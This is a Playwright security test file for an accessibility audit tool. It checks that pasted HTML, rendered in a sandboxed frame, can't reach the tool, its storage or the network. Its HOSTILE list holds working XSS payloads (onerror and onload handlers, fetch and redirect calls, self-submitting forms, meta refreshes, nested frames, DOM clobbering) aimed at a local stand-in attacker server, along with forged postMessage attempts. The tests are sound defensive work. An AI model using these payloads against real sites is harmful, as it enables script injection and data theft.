import { createServer } from 'node:http';
import { expect, test } from '@playwright/test';
import type { Page } from '@playwright/test';
import { answer, auditCode, frameOf, openQuestion } from './views';

/** A server that belongs to the attacker. It answers everything, and keeps what it was asked for. */
const attacker = { at: '', asked: Array<string>() };
const server = createServer((request, response) => {
  attacker.asked.push(request.url ?? '');
  response.setHeader('access-control-allow-origin', '*').end('body { color: red }');
});
test.beforeAll(async () => {
  await new Promise<void>((ready) => server.listen(0, '127.0.0.1', ready));
  const where = server.address();
  if (where === null || typeof where === 'string') throw new Error('The server has no port');
  attacker.at = `http://127.0.0.1:${where.port}`;
});
test.beforeEach(() => {
  attacker.asked = [];
});
test.afterAll(() => {
  server.close();
});

/** What an attack does as soon as it can run. */
const harm = (at: string) =>
  `document.documentElement.dataset.ran='yes';try{localStorage.setItem('stolen','1')}catch{};try{parent.document.title='taken'}catch{};try{top.location='${at}/top'}catch{};fetch('${at}/fetch');parent.postMessage({is:'blocked',key:'guess',list:[{what:'img-src',address:'https://forged.example/'}],count:1},'*')`;

const HOSTILE: readonly { name: string; code: (at: string) => string }[] = [
  {
    name: 'a script that runs at the start',
    code: (at) =>
      `<script>${harm(at)}</script><script src="${at}/start.js"></script><script type="module">import '${at}/module.js'</script>`,
  },
  {
    name: 'a script on a picture that fails to load',
    code: (at) =>
      `<img src="x:" onerror="${harm(at)}"><svg onload="${harm(at)}"></svg><details open ontoggle="${harm(at)}"><summary>More</summary></details><input autofocus onfocus="${harm(at)}">`,
  },
  {
    name: 'pictures and styles from another address',
    code: (at) =>
      `<link rel="stylesheet" href="${at}/link.css"><link rel="preload" as="image" href="${at}/preload.png"><link rel="prefetch" href="${at}/prefetch"><style>@import "${at}/import.css";@font-face{font-family:f;src:url(${at}/font.woff2)}p{font-family:f;background:url(${at}/background.png);cursor:url(${at}/cursor.png),auto}</style><p>Words</p><img src="${at}/picture.png"><img srcset="${at}/set.png 2x"><picture><source srcset="${at}/source.png"><img alt=""></picture><video poster="${at}/poster.png" src="${at}/film.mp4" autoplay></video><audio src="${at}/sound.mp3" autoplay></audio><svg><image href="${at}/svg.png"/><use href="${at}/use.svg#a"/></svg><input type="image" src="${at}/button.png">`,
  },
  {
    name: 'a form that sends itself',
    code: (at) =>
      `<form id="send" action="${at}/form" method="post"><input name="secret" value="1"><button autofocus>Go</button></form><script>document.forms[0].submit()</script><img src="x:" onerror="document.forms[0].submit()">`,
  },
  {
    name: 'a page that moves on, or changes its base address',
    code: (at) =>
      `<base href="${at}/base/"><meta http-equiv="refresh" content="0; url=${at}/now"><META HTTP-EQUIV="Refresh" CONTENT="1; URL=${at}/later"><noscript><p title="</noscript><meta http-equiv=refresh content='0;url=${at}/hidden'>"></noscript><template><meta http-equiv="refresh" content="0; url=${at}/template"></template><img src="relative.png">`,
  },
  {
    name: 'a frame inside the frame',
    code: (at) =>
      `<iframe src="${at}/frame"></iframe><iframe srcdoc="<script>${harm(at).replaceAll("'", '&#39;')}</script><img src='${at}/inner.png'>"></iframe><object data="${at}/object"></object><embed src="${at}/embed"><iframe src="data:text/html,<img src='${at}/data.png'>"></iframe>`,
  },
  {
    name: 'elements named like the browser’s own functions',
    code: (at) =>
      `${['querySelectorAll', 'getElementById', 'createElement', 'documentElement', 'body', 'defaultView', 'evaluate', 'addEventListener'].map((n) => `<img name="${n}" alt="">`).join('')}<form><input name="attributes" aria-label="a"><input name="parentNode" aria-label="b"><input id="nodeType" aria-label="c"><input name="getAttribute" aria-label="d"></form><form id="f" role="banana"></form>${['attributes', 'parentNode', 'nodeName', 'hasAttribute', 'getAttribute', 'children', 'matches', 'getRootNode'].map((n) => `<input form="f" name="${n}" aria-label="x">`).join('')}<a id="axe" href="#a">One</a><a id="parent" href="#b">Two</a><img src="${at}/named.png">`,
  },
];

const wrap = (inside: string) =>
  `<!doctype html><html lang="en"><head><title>Hostile</title></head><body><main><h1>Hostile</h1>${inside}<img class="planted" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="></main></body></html>`;

async function stillWorks(page: Page) {
  await expect(page).toHaveTitle(/^\(\d+\) Results \| Accessibility Audit Workbench$/);
  expect(await page.evaluate(() => Object.keys(localStorage))).toEqual(['j2pro-theme']);
  const found = page.locator('[data-pile="found"] .pile__count');
  const before = Number(await found.innerText());
  await page.locator('[data-pile="notChecked"]').click();
  await openQuestion(page, '2.4.7');
  await answer(page, 'No, I found a problem', 'The first link', 'Ana Example');
  await expect(found).toHaveText(String(before + 1));
}

for (const { name, code } of HOSTILE)
  test(`R7 R8 R9 nothing gets out, and the tool goes on: ${name}`, async ({ page }) => {
    // Chrome also names the requests that it stopped itself. So only one with an answer counts here.
    const elsewhere: string[] = [];
    page.on('response', (r) => {
      if (r.url().startsWith(attacker.at)) elsewhere.push(r.url());
    });
    await page.goto('/');
    await auditCode(page, wrap(code(attacker.at)));
    // Long enough for a page that wants to move on after a second.
    await page.waitForTimeout(1_300);
    expect([attacker.asked, elsewhere]).toEqual([[], []]);
    expect(
      await frameOf(page).evaluate(() => document.documentElement.dataset.ran),
    ).toBeUndefined();
    // The planted picture without words is still found, and no check was knocked out.
    await expect(
      page.getByRole('button', { name: /^Images must have alternative text/ }).last(),
    ).toBeVisible();
    await expect(page.getByText(/didn’t run\. Everything/)).toHaveCount(0);
    await stillWorks(page);
  });

test('R7 even code that does run in the frame can’t reach the tool, its storage or the network', async ({
  page,
}) => {
  await page.goto('/');
  await auditCode(page, wrap(`<form action="${attacker.at}/form"><button>Go</button></form>`));
  // This stands for a hole in the first two layers: the code runs, and the closed frame has to hold alone.
  const got = await frameOf(page).evaluate(async (at) => {
    const attempt = async (what: () => unknown) => {
      try {
        return String(await what());
      } catch (e) {
        return e instanceof Error ? e.name : 'refused';
      }
    };
    document.forms[0]?.submit();
    new Image().src = `${at}/image`;
    return {
      parent: await attempt(() => window.parent.document.title),
      storage: await attempt(() => localStorage.length),
      cookies: await attempt(() => document.cookie),
      network: await attempt(() => fetch(`${at}/fetch`)),
      popup: await attempt(() => window.open(`${at}/popup`)),
      top: await attempt(() => {
        window.top?.location.assign(`${at}/top`);
        return 'left';
      }),
    };
  }, attacker.at);
  expect(got).toEqual({
    parent: 'SecurityError',
    storage: 'SecurityError',
    cookies: 'SecurityError',
    network: 'TypeError',
    popup: 'null',
    top: 'SecurityError',
  });
  await page.waitForTimeout(300);
  expect(attacker.asked).toEqual([]);
  await stillWorks(page);
});

test('R7 a page that gets itself loaded again ends the audit, and its results are thrown away', async ({
  page,
}) => {
  await page.goto('/');
  await auditCode(page, wrap(''));
  await frameOf(page).evaluate((at) => {
    window.location.href = `${at}/second`;
  }, attacker.at);
  await expect(page.getByRole('heading', { level: 1 })).toHaveText('This audit can’t be used');
  await expect(page.locator('[data-pile="notChecked"] .pile__count')).toHaveText('55');
  await expect(page.locator('[data-pile="found"]')).toContainText('Nothing known.');
  await expect(page.locator('iframe')).toHaveCount(0);
  expect(attacker.asked).toEqual([]);
});

test('R9 names what was blocked, and says that colors may differ', async ({ page }) => {
  await page.goto('/');
  await auditCode(
    page,
    wrap(
      `<link rel="stylesheet" href="${attacker.at}/link.css"><img src="${attacker.at}/picture.png" alt="A"><p style="color:#999">Pale</p>`,
    ),
  );
  await page.getByText(/^Left out or blocked here/).click();
  const left = page.locator('.about-list[data-scrolls]');
  await expect(left).toContainText(`${attacker.at}/link.css`);
  await expect(left).toContainText(`${attacker.at}/picture.png`);
  await expect(
    page.getByText('Styles or pictures from elsewhere are missing', { exact: false }),
  ).toBeVisible();
  await page.getByRole('button', { name: /color contrast/ }).click();
  await expect(page.getByText('Colors may differ from the real page')).toBeVisible();
});

test('R7 R11 no name that a form can carry knocks out a check', async ({ page }) => {
  await page.goto('/');
  const names = await page.evaluate(() => {
    const all: string[] = [];
    for (let o: unknown = HTMLFormElement.prototype; o; o = Object.getPrototypeOf(o))
      all.push(...Object.getOwnPropertyNames(o));
    return all.filter((name) => /^[a-z]\w*$/i.test(name));
  });
  expect(names.length).toBeGreaterThan(300);
  const form = (name: string) => `<form><input name="${name}" aria-label="${name}"></form>`;
  await auditCode(page, wrap(names.map(form).join('')));
  await expect(page.getByText(/didn’t run\. Everything/)).toHaveCount(0);
});

test('R7 R13 no name that a page can carry knocks out the first reading', async ({ page }) => {
  await page.goto('/');
  const names = await page.evaluate(() => {
    const all: string[] = [];
    for (let o: unknown = Document.prototype; o; o = Object.getPrototypeOf(o))
      all.push(...Object.getOwnPropertyNames(o));
    return all.filter((name) => /^[a-z]\w*$/i.test(name));
  });
  expect(names.length).toBeGreaterThan(200);
  // The page is read in pieces of 2,000 letters, so the names are there before the next piece is read.
  const form = (name: string) => `<form name="${name}"></form>`;
  await auditCode(page, wrap(names.map(form).join('') + '<p>Some text</p>'.repeat(300)));
  await expect(page.getByText(/didn’t run\. Everything/)).toHaveCount(0);
});
/** A message in exactly the shape the tool takes. In each test below, only the one thing that is named is wrong with it. */
const FORGED = 'https://forged.example/';
const forged = (key: string) => ({
  is: 'blocked',
  key,
  list: [{ what: 'img-src', address: FORGED }],
  count: 1,
});

/** The key never stands in the page. This listens where the checks listen, and a page can’t do that. */
const hearKey = (page: Page) =>
  page.addInitScript(() => {
    window.addEventListener('message', (e: MessageEvent<{ is?: string; key?: string }>) => {
      if (e.data.is === 'start') document.documentElement.dataset.key = e.data.key;
    });
  });

test('R10 a message counts only from the frame of this audit, and only with its key', async ({
  page,
}) => {
  await hearKey(page);
  await page.goto('/');
  await auditCode(page, wrap(''));
  const key = await frameOf(page).evaluate(() => document.documentElement.dataset.key ?? '');
  expect(key).toHaveLength(36);
  const taken = page.locator('.about-list').getByText(FORGED);
  const post = (m: object) => window.parent.postMessage(m, '*');

  await frameOf(page).evaluate(post, forged('guess'));
  await page.waitForTimeout(200);
  await expect(taken, 'the wrong key').toHaveCount(0);

  await page.evaluate(post, forged(key));
  await page.waitForTimeout(200);
  await expect(taken, 'the tool’s own window').toHaveCount(0);

  // Another closed frame has no address either. Only its place gives it away.
  await page.evaluate(() => {
    const other = document.createElement('iframe');
    other.name = 'other';
    other.setAttribute('sandbox', 'allow-scripts');
    other.srcdoc = '<p>Other</p>';
    document.body.append(other);
  });
  await expect
    .poll(() => page.frame('other')?.evaluate(() => document.body.innerText))
    .toBe('Other');
  await page.frame('other')?.evaluate(post, forged(key));
  await page.waitForTimeout(200);
  await expect(taken, 'another frame').toHaveCount(0);

  // The same message with nothing wrong is taken. So the three above failed for the reason they should.
  await frameOf(page).evaluate(post, forged(key));
  await expect(taken).toHaveCount(1);
});

test('R10 false results with a guessed key don’t get in while the checks run', async ({ page }) => {
  await page.addInitScript(() => {
    window.addEventListener('message', (e: MessageEvent<{ is?: string }>) => {
      if (e.data.is !== 'start') return;
      const key = 'guess';
      const rule = { id: 'image-alt', help: 'x', link: 'x', tags: ['wcag111'] };
      const quiet = { failed: [], failedCount: 0, unsure: [], unsureCount: 0 };
      const all = { seen: [], counts: [], empty: false, frames: 0 };
      for (const m of [
        { is: 'begun', key, axe: '4', rules: [rule], ...all },
        { is: 'results', key, rules: [{ id: 'image-alt', ran: true, ...quiet }] },
        { is: 'ended', key, height: 900 },
      ])
        window.parent.postMessage(m, '*');
    });
  });
  await page.goto('/');
  await auditCode(page, wrap(''));
  await expect(page.locator('h1')).toContainText('Software found 1 problem in 1 criterion.');
});

test('R11 a page nested so deep that the checks don’t end is stopped after 20 seconds', async ({
  page,
}) => {
  test.setTimeout(75_000);
  const deep = `<style>div{position:relative}</style>${'<div>'.repeat(400)}${'<a href=#a>b</a>'.repeat(9_000)}<img src="${attacker.at}/deep.png">`;
  await page.goto('/');
  const start = Date.now();
  await page.getByLabel('HTML code of the page').fill(wrap(deep));
  await page.getByRole('button', { name: 'Audit the pasted page' }).click();
  await expect(page.locator('.piles')).toBeVisible({ timeout: 50_000 });
  expect(Date.now() - start).toBeLessThan(35_000);
  await expect(
    page.getByText(/^Stopped after 20 seconds\. \d+ checks? of \d+ didn’t run/),
  ).toBeVisible();
  expect(attacker.asked).toEqual([]);
  await stillWorks(page);
});
